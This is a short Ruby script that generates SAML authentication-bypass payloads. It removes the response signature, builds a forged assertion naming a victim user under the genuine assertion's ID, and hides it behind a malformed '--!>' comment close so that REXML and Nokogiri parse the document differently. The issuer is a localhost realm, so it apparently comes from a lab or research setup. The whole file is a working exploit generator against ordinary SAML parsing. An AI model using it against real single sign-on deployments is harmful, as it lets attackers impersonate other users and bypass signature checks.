# Build parser-differential candidates. Hide a forged victim <a:Assertion ID=G> from one parser using a
# malformed comment close, so REXML and Nokogiri disagree. ENV VICTIM, TRICK.
require 'nokogiri'
DS='http://www.w3.org/2000/09/xmldsig#'; A='urn:oasis:names:tc:SAML:2.0:assertion'; P='urn:oasis:names:tc:SAML:2.0:protocol'
victim=ENV['VICTIM']||'victim-impersonated'; trick=ENV['TRICK']||'bang'
doc=Nokogiri::XML(File.read('/in.xml'))
ns={'a'=>A,'ds'=>DS,'p'=>P}
root=doc.root
rs=root.at_xpath('./ds:Signature',ns); rs.remove if rs
gen=doc.at_xpath('//a:Assertion',ns); gid=gen['ID']
# forged assertion xml (victim), same ID, schema-ish minimal
forged=%Q{<saml:Assertion xmlns:saml="#{A}" ID="#{gid}" Version="2.0" IssueInstant="2030-01-01T00:00:00Z"><saml:Issuer>http://localhost:8080/realms/msc-rs-saml-ruby</saml:Issuer><saml:Subject><saml:NameID>#{victim}</saml:NameID></saml:Subject></saml:Assertion>}
case trick
when 'bang'  # <!-- ... --!> FORGED <!-- ... -->  (does the parser close the comment at --!> ?)
  block="<!-- x --!>#{forged}<!-- y -->"
end
# insert block right before the genuine assertion (as text so it's not re-escaped)
status=root.at_xpath('./p:Status',ns)
# place after Status, before genuine assertion: build raw string injection
xml=doc.to_xml(save_with: Nokogiri::XML::Node::SaveOptions::AS_XML)
# inject the block immediately before the first <saml:Assertion ... or <dsig.. the genuine assertion open tag
marker=xml[/<(\w+:)?Assertion\b/]
idx=xml.index(marker)
out=xml[0...idx]+block+xml[idx..-1]
STDOUT.write(out)
